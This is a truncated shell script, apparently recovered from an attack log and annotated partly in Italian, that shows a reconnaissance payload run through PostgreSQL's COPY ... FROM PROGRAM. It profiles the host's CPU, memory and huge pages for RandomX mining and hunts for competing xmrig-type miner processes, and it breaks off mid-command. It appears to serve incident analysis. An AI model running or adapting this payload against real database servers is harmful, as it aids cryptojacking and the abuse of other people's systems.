#!/bin/sh
# Reconnaissance run with COPY ... FROM PROGRAM. Reformatted (one command per line) and commented.
# Le lettere stampate con echo (A C M H R N) separano le sezioni, per il parsing lato attaccante.
# TRUNCATED in the log: ends in the middle of the last command. DO NOT EXECUTE.
{
  id                                             # utente del processo PostgreSQL
  echo A; uname -m                               # A: architettura
  echo C; nproc 2>/dev/null                      # C: numero di CPU
          grep -c processor /proc/cpuinfo
          grep -m1 "model name" /proc/cpuinfo    #    modello di CPU
  echo M; head -1 /proc/meminfo                  # M: memoria totale
  echo H; grep -i "HugePages_Total" /proc/meminfo  # H: huge pages (prestazioni RandomX)
  echo R                                         # R: miner gia' in esecuzione
  for p in /proc/[0-9]*; do
    e=$(readlink $p/exe 2>/dev/null)
    case "$e" in
      */ccd|*/pg_wal|*/xmrigMiner|*/xmrig) echo "MINER $(basename $p) $e" ;;
    esac
  done
  echo N; cat /
  # ... [troncato]
